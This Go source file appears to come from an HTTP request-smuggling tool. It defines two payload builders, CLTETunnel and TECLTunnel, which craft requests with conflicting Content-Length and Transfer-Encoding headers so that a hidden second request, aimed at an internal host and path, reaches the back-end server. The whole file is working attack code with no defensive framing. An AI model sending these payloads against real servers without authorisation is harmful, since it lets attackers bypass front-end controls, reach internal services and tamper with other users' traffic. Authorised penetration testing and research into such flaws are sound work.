package payloads

import (
	"fmt"

	"github.com/R0X4R/smuggler/pkg"
)

// CLTETunnel builds a CL.TE request that leaves a complete smuggled request for the back-end.
func CLTETunnel(t *pkg.Target, headers []string, internalHost, method, path string) []byte {
	smuggled := fmt.Sprintf("%s %s HTTP/1.1\r\nHost: %s\r\nX-Ignore: x\r\n\r\n", method, path, internalHost)
	body := "0\r\n\r\n" + smuggled
	framing := fmt.Sprintf("Content-Length: %d\r\nTransfer-Encoding: chunked\r\n", len(body))
	return []byte(head(t, headers, framing) + body)
}

// TECLTunnel builds a TE.CL request whose chunk contains a complete smuggled request.
func TECLTunnel(t *pkg.Target, headers []string, internalHost, method, path string) []byte {
	smuggled := fmt.Sprintf("%s %s HTTP/1.1\r\nHost: %s\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1\r\n", method, path, internalHost)
	body := fmt.Sprintf("%x\r\n%s\r\n0\r\n\r\n", len(smuggled), smuggled)
	framing := "Content-Length: 4\r\nTransfer-Encoding: chunked\r\n"
	return []byte(head(t, headers, framing) + body)
}
